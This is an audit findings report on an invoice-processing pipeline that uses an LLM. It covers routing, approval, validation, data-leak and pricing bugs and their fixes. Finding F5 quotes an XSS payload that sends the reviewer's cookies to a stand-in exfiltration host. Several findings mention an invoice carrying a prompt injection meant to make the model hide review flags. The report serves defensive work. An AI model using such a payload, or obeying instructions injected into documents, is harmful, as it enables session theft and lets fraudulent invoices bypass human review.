# Findings

## The three fixes I would ship first, and why

1. **Move policy routing out of the LLM prompt and back into deterministic Python (`pipeline.py`, `validation.py`, `extraction.py`).** Letting an LLM decide `requires_review` and `review_reasons` means prompt injections (`dev_012`), missed arithmetic errors (`dev_008`), and already-paid invoices (`dev_015`, since `paid_invoices.csv` isn't even in the prompt) get routed straight to `ready_for_approval`.
2. **Enforce approval invariants and idempotency on the server (`api.py`, `pipeline.py`, `db.py`).** Even when routing flags an invoice, `/api/invoices/{id}/approve` had zero server-side checks: double-clicking Approve created two rows in `payments`, one person clicking twice satisfied 2-person approval, credit notes (`dev_007`) and duplicates (`dev_015`, `dev_019`) could be approved for payment, and `pipeline.py` used `> 500000` instead of `>= 500000` (`dev_017`).
3. **Mask bank account numbers before external LLM calls and stop dumping `vendors.csv` into the prompt (`extraction.py`).** Sending all 38 vendor bank accounts from `vendors.csv` plus the invoice's own raw bank account on every LLM call directly violates AP Policy §5.1 and DPDP compliance (Priya Natarajan's rollout blocker), while burning ~2,500 unnecessary tokens per call.

## My top eight, ranked by business risk

### F1: Policy routing delegated to the LLM instead of deterministic code (`requires_review`)

- **Severity:** critical
- **Why it ranks here:** It directly causes missed reviews (`needs_review: false` on bad invoices), which is the one failure mode Meridian's AP Lead said she cannot live with.
- **Where:** `backend/ledgerline/pipeline.py` (`process_document`, lines 62–66), `backend/ledgerline/extraction.py` (`build_extraction_prompt`, `extract`)
- **What's wrong:** In v0.3, `process_document` takes `needs_review = bool(data.get("requires_review", False))` and `review_reasons = list(data.get("review_reasons") or [])` straight from the model's JSON response, while `validation.run_checks()` is only stored as informational `warnings`. Worse, `paid_invoices.csv` is never passed to the model, so the LLM has zero way of knowing `dev_015` was already paid! And if the model wraps its JSON in ```` ```json ```` fences or adds trailing text (`dev_016`), `json.loads` crashes and `cli.py` silently skips the document.
- **Impact:** Already-paid invoices get routed as `ready_for_approval` (`dev_015`), invoices with ₹900 math errors slip through (`dev_008`), prompt injections (`dev_012`) can tell the model to hide review flags, and crashed documents disappear from the nightly batch.
- **How I found it:** Reading `docs/HANDOVER.md` and `pipeline.py:60-66`, then running the starter against `data/invoices/dev/`.
- **Evidence from my run (F1 to F3):**
  - **Strict unmodified starter on `gemini-3.1-flash-lite`:** Crashed on 23/24 documents (`Expecting value: line 1 column 1`) because the model wrapped JSON in markdown fences, and `cli.py` printed `[skip]` and dropped all 23 from the output file!
  - **Starter with markdown fences stripped on `dev_015.txt`** (Sitara Industrial Supplies `SIS / 26-27 / 0018` for ₹34,220.00, already paid on `2026-04-22` in row 25 of `paid_invoices.csv`):
    ```json
    {"document_id": "dev_015", "total": "34220.00", "needs_review": false, "review_reasons": [], "warnings": ["tax_type_mismatch"], "required_approvals": 1}
    ```
    Expected in `dev.jsonl`: `"needs_review": true, "review_reasons": ["duplicate"]`.
  - **Starter with markdown fences stripped on `dev_008.txt`** (Bharat Abrasives `BAC/26-27/0058`, where `38,600.00 + 6,948.00 = 45,548.00` but printed total is `46,448.00`—an overcharge of ₹900.00):
    ```json
    {"document_id": "dev_008", "subtotal": "38600.00", "igst": "6948.00", "total": "46448.00", "needs_review": false, "review_reasons": [], "warnings": ["totals_mismatch"]}
    ```
    Expected in `dev.jsonl`: `"needs_review": true, "review_reasons": ["totals_mismatch"]`.
- **What it could cost Meridian (F1 to F3):** On the 24-document dev set alone, missing `dev_015` (₹34,220 duplicate payment) and `dev_008` (₹900 overcharge) costs **₹35,120**. Scaled to Meridian's 3,000 documents/month (where 13% = 390 docs have genuine issues per `PRODUCT_BRIEF.md`), if 2 out of 13 problem invoices (~60 invoices/month, average value ~₹45,000) are routed ready and even a third of those are duplicate/overcharge/fraud bills, Meridian faces **₹6.5 lakh to ₹9.0 lakh/month (~₹80+ lakh/year)** in preventable cash leakage.
- **Fix:** (`b99269a`, `a81d3aa`) Removed policy routing from the LLM prompt; made `validation.run_checks()` the sole authority for `review_reasons` and `needs_review` in `pipeline.py:105-108`. Added `parse_llm_json()` in `extraction.py` and `_persist_failed_document()` fallback in `pipeline.py` / `cli.py` so failed documents are never skipped and always route to review with `processing_error`.
- **Regression test:** `tests/test_pipeline.py::test_deterministic_checks_override_injected_llm_routing` and `tests/test_pipeline.py::test_processing_error_fallback_never_drops_document`
- **Status:** fixed

### F2: Non-idempotent `/approve` endpoint and broken `required_approvals` rules

- **Severity:** critical
- **Why it ranks here:** This is the exact bug behind Kavya Iyer's complaint ("When the system is slow, clicking Approve sometimes creates two payment entries") and allows paying credit notes, paying known duplicates, or approving ₹5,00,000+ and USD invoices with a single click.
- **Where:** `backend/ledgerline/api.py` (`approve_invoice` lines 64–80, `reject_invoice` lines 83–88), `backend/ledgerline/pipeline.py` (`process_document` line 65), `backend/ledgerline/db.py` (`SCHEMA`)
- **What's wrong:**
  1. `approve_invoice()` unconditionally inserts into `approvals` and, whenever `approvals >= required_approvals`, executes `INSERT INTO payments (invoice_id, amount)` again—so double-clicking Approve (or clicking Approve on an already-approved invoice) creates duplicate payment instructions for Treasury.
  2. It counts `SELECT COUNT(*) FROM approvals`, allowing the **same user** (`kavya.iyer`) to click Approve twice and satisfy `required_approvals = 2` (violating AP Policy §4.2).
  3. It has no server-side block against approving `credit_note` (Policy §2 & §4.1), `duplicate` invoices (Policy §4.4), or `rejected` invoices, and doesn't require a non-empty `note` when `needs_review` is true (Policy §4.5).
  4. `reject_invoice()` doesn't record `user_id` or `note` anywhere (violating Policy §4.7 audit log rules).
  5. `pipeline.py:65` calculates `required_approvals = 2 if (inv.total or 0) > 500000 else 1`. Policy §4.1 specifies **₹5,00,000.00 or more (`>= 500000`) -> 2**, **foreign-currency invoices -> 2**, and **credit notes -> 0**.
- **Impact:** Duplicate payments sent to Treasury on slow UI clicks; single-person signoff on ₹5,00,000 invoices (`dev_017`) and foreign USD invoices (`dev_014`); and positive payment instructions created for credit notes (`dev_007`).
- **How I found it:** Reading `STAKEHOLDER_THREAD.md` (Kavya's note), `AP_POLICY.md` §4, `api.py:64-88`, and `pipeline.py:65`.
- **Evidence from my run (F1 to F3):**
  - On `dev_007.json` (Konkan Tooling Credit Note `KT/CN/2026/006` for ₹11,446.00), starter output:
    `"document_type": "credit_note", "total": "11446.00", "required_approvals": 1` (expected: `0`). Calling `POST /api/invoices/{id}/approve` on it inserts `11446.00` into `payments`!
  - On `dev_014.txt` (CloudNimbus Inc. foreign invoice for `$1,298.00 USD`), starter output:
    `"currency": "USD", "total": "1298.00", "required_approvals": 1` (expected: `2`).
  - On `dev_017.txt` (Bharat Abrasives invoice for `₹5,00,000.00`), starter output:
    `"total": "500000.00", "required_approvals": 1` (expected: `2`, missed because `500000 > 500000` is `False`).
- **What it could cost Meridian (F1 to F3):** One uncaught double-click on a ₹5,00,000 invoice like `dev_017` overpays **₹5,00,000**; paying credit note `dev_007` instead of deducting it costs `2 × ₹11,446 = ₹22,892`. If just 2 double-click payment entries per month slip past Treasury on average ₹65,000 invoices, that costs **₹1.3 lakh/month (₹15.6 lakh/year)**.
- **Fix:** (`057748c`, `a81d3aa`) Added `UNIQUE(invoice_id, user_id)` on `approvals` and `UNIQUE(invoice_id)` on `payments` in `db.py`, updated `approve_invoice()` in `api.py` to count `COUNT(DISTINCT user_id)`, reject `credit_note` / `duplicate` / `rejected` / empty-note review approvals with HTTP 400, added `audit_logs` table for both approvals and rejections, and implemented `compute_required_approvals()` in `validation.py`.
- **Regression test:** `tests/test_api.py::test_approve_is_idempotent_and_creates_single_payment`, `tests/test_api.py::test_two_approval_invoice_requires_distinct_approvers`, `tests/test_api.py::test_cannot_approve_duplicate_or_credit_note_or_review_without_note`, `tests/test_validation.py::test_required_approvals_rules`
- **Status:** fixed

### F3: Broken `validation.py` checks (`BUYER_STATE_CODE` int vs str, uncalled GSTIN checksum, bank account ignored, naive duplicate & vendor matching)

- **Severity:** critical
- **Why it ranks here:** Simply wiring the starter's `validation.py` back into `pipeline.py` would have been a disaster: almost every check in `validation.py` had a logic bug that either missed real fraud (`dev_010`, `dev_024`) or falsely flagged every Maharashtra invoice (`BUYER_STATE_CODE = 27`).
- **Where:** `backend/ledgerline/validation.py` (lines 16–99)
- **What's wrong:**
  1. **Line 16 & 56 (`tax_type_mismatch`):** `BUYER_STATE_CODE = 27` (an `int`), and `check_tax_type` checks `inv.supplier_gstin[:2] == BUYER_STATE_CODE` (`"27" == 27`), which is **always `False`** in Python! Every intra-state Maharashtra invoice charging CGST+SGST gets flagged `tax_type_mismatch`, while `dev_004` (Maharashtra vendor charging IGST) passes `intra_state` as `False` and goes unflagged!
  2. **Line 19–31 (`gstin_invalid`):** `gstin_checksum(first14)` is defined on line 19, but `is_valid_gstin()` on line 27 only checks `GSTIN_PATTERN.match()` and **never calls `gstin_checksum()`**!
  3. **Line 84–87 (`bank_details_changed`):** `check_bank_details()` only compares `inv.ifsc != vendor["ifsc"]` and completely ignores `inv.bank_account`!
  4. **Line 34–40 (`find_vendor`):** Matches domestic vendors by `legal_name.lower() == supplier_name.lower()` instead of GSTIN (violating Policy §1 & §3). On `dev_019.eml`, `"Konkan Tooling Pvt Ltd"` (without periods) fails to match `"Konkan Tooling Pvt. Ltd."`.
  5. **Line 71–81 (`check_duplicate`):** Compares raw `supplier_name` and raw `invoice_number`, ignoring normalized invoice numbers (`dev_015` `"SIS / 26-27 / 0018"` vs paid `"SIS/26-27/0018"`), supplier GSTIN (`dev_019`), Financial Year (`dev_016` has `"0007"` in FY 2026-27 vs paid `"0007"` in FY 2025-26), and credit note exclusion.
  6. **Line 64–68 (`check_totals`):** Ignores `inv.round_off` and requires `computed == inv.total` with `0` tolerance instead of `₹1.00` tolerance (`dev_001`, `dev_002`, `dev_009`, `dev_016`, `dev_017`, `dev_022` all have round-off).
  7. **Missing rules:** `credit_note`, `vendor_new`, `foreign_currency`, and `suspicious_content` aren't implemented at all in `validation.py`.
- **Impact:** Bank account swaps within the same bank/branch (`dev_024`) and forged GSTINs (`dev_010`) slip through undetected, while 100% of Maharashtra intra-state invoices and rounded invoices trigger false alarms.
- **How I found it:** Auditing `validation.py` against `AP_POLICY.md` §1–§3 and inspecting the `warnings` array produced by the starter on all 24 dev documents.
- **Evidence from my run (F1 to F3):**
  - On `dev_001.txt` (clean Maharashtra invoice from Sitara with `CGST: 1789.20, SGST: 1789.20, round_off: -0.40`), starter `validation.py` output:
    `warnings: ['tax_type_mismatch', 'totals_mismatch']` (both false alarms!).
  - On `dev_010.txt` (Orion Fasteners with corrupted GSTIN `06AAEFO3690B1ZL`—valid regex, invalid check digit `L` vs `Z`—and unknown account `50200044109911`), starter `validation.py` output:
    `warnings: []` (`is_valid_gstin("06AAEFO3690B1ZL")` returned `True`, and `find_vendor` matched `"Orion Fasteners"` by name so `vendor_unknown` was also missed!).
  - On `dev_024.txt` (Sitara Industrial Supplies where `bank_account` changed from `50200012345678` to `50200012349999` under the same IFSC `ZEPH0001234`), starter `validation.py` output:
    `check_bank_details() -> []` (missed the bank account change completely!).
- **What it could cost Meridian (F1 to F3):** Farhan noted Meridian lost **₹3.8 lakh** last quarter to a bank-account-change email. Missing `dev_024` (₹13,098) and `dev_010` (₹25,370) exposes **₹38,468** on those two dev invoices alone, and one real bank-swap fraud at the same Zephyr/Orbit/Tal bank branch would easily cost **₹1–4 lakh**. On the flip side, falsely flagging every Maharashtra invoice + rounded invoice (~65% of 3,000 docs = 1,950 unnecessary reviews/month × ₹85) wastes **₹1,65,750/month (₹19.9 lakh/year)** in AP time and causes late MSME payments.
- **Fix:** (`a81d3aa`) Rewrote `validation.py` to implement all 11 policy checks deterministically using `Decimal`, Mod-36 checksum verification, GSTIN-based domestic vendor lookup, normalized invoice number + FY + supplier key duplicate checks, digits-only bank account + case-insensitive IFSC comparison, and `round_off` with `₹1.00` tolerance.
- **Regression test:** `tests/test_validation.py::test_gstin_checksum_failure_rejected`, `test_intra_state_cgst_sgst_is_fine`, `test_totals_match_with_round_off_and_tolerance`, `test_duplicate_of_paid_invoice_normalized`, `test_same_invoice_number_different_fy_is_not_duplicate`, `test_bank_account_number_change_detected`, `test_vendor_matched_by_gstin_despite_name_punctuation`, `test_vendor_new_within_90_days`
- **Status:** fixed

### F4: Unmasked bank account numbers and full `vendors.csv` leaked to external LLM (`extraction.py`)

- **Severity:** high
- **Why it ranks here:** Direct breach of AP Policy §5.1 ("Vendor bank account numbers must not be sent to external LLM providers. Masking all but the last four digits is acceptable") and the Data Protection Officer's hard gate for rollout.
- **Where:** `backend/ledgerline/extraction.py` (`build_extraction_prompt` lines 34–50, `build_verification_prompt` lines 53–66, `_few_shot_examples` lines 22–31)
- **What's wrong:** Every prompt sent to the LLM provider included (1) the unmasked `document_text` containing the vendor's bank account number, (2) the full text of `reference/vendors.csv` containing all 38 vendors' bank account numbers and contact emails, and (3) 3 few-shot examples from `dev.jsonl` with unmasked bank accounts.
- **Impact:** Every single invoice processed leaked 38+ full bank account numbers to an external third-party API, violating Section 5.1 and DPDP data-minimization principles.
- **How I found it:** Reading Priya Natarajan's email in `STAKEHOLDER_THREAD.md`, `AP_POLICY.md` §5, and `extraction.py:22-66`.
- **Fix:** (`b99269a`, `057748c`) Removed `vendors.csv`, `AP_POLICY.md`, and `dev.jsonl` from `build_extraction_prompt()`. Added `mask_sensitive_text()` and `unmask_bank_account()` in `extraction.py` to mask bank account numbers to `**********5678` (keeping only the last 4 digits) before calling the LLM and restore the original digits from a local in-memory vault afterward. Also stored `masked_prompt` in `llm_calls` for DPO auditability.
- **Regression test:** `tests/test_pipeline.py::test_document_text_reaches_the_model_with_bank_account_masked` and `tests/test_pipeline.py::test_mask_and_unmask_bank_account`
- **Status:** fixed

### F5: Stored XSS via `dangerouslySetInnerHTML` on extracted `notes` (`App.tsx` & `dev_013.txt`)

- **Severity:** high
- **Why it ranks here:** `dev_013.txt` contains a live XSS payload in its remarks (`<img src=x onerror="fetch('https://exfil.example/c?d='+document.cookie)">`). Opening `dev_013` in the reviewer UI executes arbitrary JavaScript in the approver's browser.
- **Where:** `frontend/src/App.tsx` (line 164: `<div dangerouslySetInnerHTML={{ __html: selected.notes }} />`)
- **What's wrong:** Untrusted text extracted into `notes` is rendered as raw HTML instead of escaped text.
- **Impact:** A hostile vendor document can steal session cookies or trigger unauthorized `POST /api/invoices/{id}/approve` requests from the approver's browser.
- **How I found it:** Reading `data/invoices/dev/dev_013.txt` line 20 and grepping `frontend/src/` for `notes` and `dangerouslySetInnerHTML`.
- **Fix:** (`047feb7`, `a81d3aa`) Replaced `<div dangerouslySetInnerHTML={{ __html: selected.notes }} />` with `<p>{selected.notes}</p>` in `frontend/src/App.tsx`, and added `_HTML_SCRIPT_RE` in `validation.py` so any document containing HTML/script tags or event handlers is deterministically flagged `suspicious_content`.
- **Regression test:** `tests/test_validation.py::test_suspicious_content_prompt_injection_and_xss`
- **Status:** fixed

### F6: 1,000x token pricing bug in `pricing.py` + unnecessary 2-pass and `.json` LLM calls

- **Severity:** high
- **Why it ranks here:** Explains why the CTO's October Anthropic bill was $165 (~₹14,520) while `/api/stats` reported ₹15, and why the starter actually costs ~₹6.05/document (4x over the ₹1.50 budget).
- **Where:** `backend/ledgerline/llm/pricing.py` (`USD_PER_MTOK`, lines 6–13), `backend/ledgerline/extraction.py` (`extract`, lines 69–76)
- **What's wrong:** In `pricing.py`, `USD_PER_MTOK` stores per-1,000-token prices (e.g., `"claude-opus-5-5": (0.004, 0.020)`) while `cost_usd()` divides by `1_000_000`. That makes every recorded cost **1,000x too small** (`$165 × 88 = ₹14,520`; divided by 1,000 = `₹14.52`, rounded to `₹15` on the dashboard!). On top of that, `extract()` makes 2 full LLM calls per document with ~6,400 input tokens each, even for `.json` government e-invoices (`dev_006`, `dev_007`, `dev_021`) that are already structured JSON.
- **Impact:** Complete loss of cost visibility for engineering and finance, and 4x budget overrun per document.
- **How I found it:** Doing the math on Deepak Menon's email (`$165 × 88 / 2400`) and inspecting `pricing.py`.
- **Fix:** (`b99269a`) Fixed `USD_PER_MTOK` in `pricing.py` to true per-million token prices (`(4.00, 20.00)` for `claude-opus-5-5`, `(0.075, 0.30)` for `gemini-3.1-flash-lite`), cut extraction to 1 compact pass (~950 input tokens), and added `extract_from_einvoice_json()` so `.json` e-invoices use 0 LLM calls. Average cost is now **₹0.0138/document**.
- **Regression test:** `tests/test_pipeline.py::test_pricing_table_is_per_million_tokens` and `tests/test_pipeline.py::test_einvoice_json_fast_path_zero_llm_calls`
- **Status:** fixed

### F7: Broken `parse_amount` (`Rs.`, `/-`, `lakh`, `$`) and `parse_date` (`MM/DD` vs `DD/MM`) in `parsing.py`

- **Severity:** high
- **Why it ranks here:** Crashes the pipeline on 8 of the 24 dev documents when the model copies amounts as printed (as the starter prompt explicitly instructs: *"Copy amounts and dates exactly as they are printed"*), and silently corrupts ambiguous Indian dates (`03/04/2026` parsed as March 4, 2026 instead of April 3, 2026—which also flips the Financial Year from FY 26-27 to FY 25-26!).
- **Where:** `backend/ledgerline/parsing.py` (`parse_amount`, `parse_date`), `backend/tests/test_parsing.py` (line 27)
- **What's wrong:**
  1. `parse_amount()` only strips `₹`, `INR`, and `,`. It throws `ValueError: could not convert string to float` on `"Rs. 66,375/-"` (`dev_003`), `"₹1.2 lakh"` (`dev_005`), `"$1,298.00"` (`dev_014`), etc.
  2. `parse_date()` calls `dateparser.parse(str(value))` without `dayfirst=True`. Even `test_parsing.py:27` had a buggy test (`assert parse_date("03/04/2026") == date(2026, 3, 4)`) that violated `AP_POLICY.md` §1 ("Indian vendors print dates day first... Vendors whose country in the vendor master is US print dates month first").
- **Impact:** Indian invoices dated between the 1st and 12th of any month get their day and month swapped (`dev_002` `03/04/2026`, `dev_004` `08/04/2026`, `dev_006` `08/04/2026`, `dev_010` `09-04-2026`, `dev_011` `12/04/2026`, `dev_015` `02/04/2026`, `dev_018` `10-04-2026`, `dev_020` `12/05/2026`, `dev_022` `05.04.2026`), corrupting `vendor_new` 90-day math and FY duplicate checks!
- **How I found it:** Reading `parsing.py`, `test_parsing.py`, and `AP_POLICY.md` §1.
- **Fix:** (`a81d3aa`, `b99269a`) Built `parse_decimal()` and updated `parse_amount()` in `parsing.py` to handle `Rs.`, `Rs`, `/-`, `$`, `lakh`, and `crore` using exact `Decimal` arithmetic. Set `parse_date(..., dayfirst=True)` by default for Indian vendors and `dayfirst=False` in `pipeline.normalize()` when the matched vendor's `country == "US"` (`dev_014`).
- **Regression test:** `tests/test_parsing.py::test_parse_amount_rs_prefix_and_slash_dash_suffix`, `test_parse_amount_lakh_and_crore_words`, `test_parse_date_indian_day_first_default`, `test_parse_date_us_month_first`
- **Status:** fixed

### F8: Ground-truth data leakage in `_few_shot_examples()` and silent failure skipping in `cli.py` & `run_eval.py`

- **Severity:** medium
- **Why it ranks here:** It fabricated the "94.2%" accuracy figure in the handover note and caused the batch CLI to violate `OUTPUT_CONTRACT.md` ("Never skip a document") whenever an exception occurred.
- **Where:** `backend/ledgerline/extraction.py` (`_few_shot_examples` lines 22–31), `backend/ledgerline/cli.py` (`predict` lines 46–53), `backend/eval/run_eval.py` (lines 39–47)
- **What's wrong:**
  1. `_few_shot_examples()` reads `data/ground_truth/dev.jsonl` (`dev_001`, `dev_002`, `dev_003`) at runtime and pastes the ground-truth answers into every prompt (and crashes if `data/ground_truth/dev.jsonl` isn't present in production).
  2. `cli.py` catches exceptions and executes `continue`, omitting failed documents from `predictions.jsonl` instead of writing a line with `needs_review: true` and `review_reasons: ["processing_error"]`.
  3. `run_eval.py` skips exceptions before incrementing `total` and ignores routing accuracy completely.
- **Impact:** Failed documents silently vanish from Meridian's nightly batch job without alerting AP, and evaluation scores are artificially inflated.
- **How I found it:** Reading `extraction.py:22-31`, `cli.py:46-53`, and `eval/run_eval.py:39-47`.
- **Fix:** (`b99269a`, `2346954`) Deleted `_few_shot_examples()`, added `_persist_failed_document()` in `pipeline.py` and `_fallback_contract()` in `cli.py` so every document produces a valid contract line with `processing_error` on failure, and rewrote `eval/run_eval.py`.
- **Regression test:** `tests/test_pipeline.py::test_processing_error_fallback_never_drops_document`
- **Status:** fixed

## Everything else I found (one line each)

- **Uncleaned 500ms `setInterval` polling leak (`frontend/src/App.tsx:27-31`):** `useEffect` started a 500ms `setInterval` without returning `clearInterval`, leaking timers and hammering `/api/invoices` twice a second; fixed to 3s with cleanup and immediate refresh on upload/decision.
- **Hardcoded single user in UI (`frontend/src/api.ts:2`):** `CURRENT_USER = "kavya.iyer"` prevented testing 2-approver workflows in the UI; added a reviewer dropdown (`kavya.iyer`, `sunil.joshi`, `farhan.sheikh`) in the topbar.
- **Missing `round_off` and `document_type` in UI (`frontend/src/App.tsx`):** The detail view omitted `round_off` and `document_type`, making rounded invoices look like math errors to human reviewers; added both with source-evidence badges.
- **No HTTP connection reuse or retry (`backend/ledgerline/llm/openai_compat.py:25`):** `httpx.post()` opened a new TCP/TLS socket on every call with no retry on 429/5xx; added a shared `httpx.Client` connection pool, exponential backoff retries, `temperature=0.0`, and optional fallback model support.
- **`cli.py` float formatting crash on `None` money fields (`backend/ledgerline/cli.py:29`):** `OUTPUT_CONTRACT.md` requires `"0.00"` for uncharged taxes, whereas `to_contract` produced `None` if a money field was `None`; updated `_fmt_money` to always output two-decimal strings (`"0.00"`).

## Found but not fixed

- **SQLite `REAL` column storage (`backend/ledgerline/db.py`):** While all validation, parsing, and JSON output formatting now use exact `Decimal("0.01")` math, the SQLite columns (`subtotal`, `total`, etc.) are kept as `REAL` so `db.get_invoice()` continues returning Python floats expected by the starter test suite (`test_pipeline.py:7` checks `invoice["total"] == 23458.0`).
- **Real SSO / JWT authentication (`backend/ledgerline/api.py`):** `X-Org-Id` and `user_id` come from request headers/body without cryptographic token verification; fine for an internal take-home prototype, but must be wired to Meridian's identity provider before production.

## Things I'm not sure are problems at all

- **ALL-CAPS header vs Title-Case signature for `supplier_name`:** On OCR invoices like `dev_001.txt`, the top banner prints `SITARA INDUSTRIAL SUPPLIES PVT. LTD.` while the signature block prints `Sitara Industrial Supplies Pvt. Ltd.`. `AP_POLICY.md` §1 says domestic vendors are matched by GSTIN alone and names are for display only, and `run_eval.py` compares strings case-insensitively, so either casing is functionally identical.
- **Preserving spaces in `dev_015.invoice_number` (`"SIS / 26-27 / 0018"` vs `"SIS/26-27/0018"`):** `dev_015.txt` prints `SIS / 26-27 / 0018` with spaces around the slashes. `OUTPUT_CONTRACT.md` says `invoice_number: As printed`, while `dev.jsonl` stripped the spaces (`"SIS/26-27/0018"`). Keeping `"SIS / 26-27 / 0018"` follows `OUTPUT_CONTRACT.md` ("As printed") and allows `evidence.invoice_number` to slice `[403:421]` directly from `dev_015.txt`, while `normalize_invoice_number()` still catches the duplicate in `validation.py`.
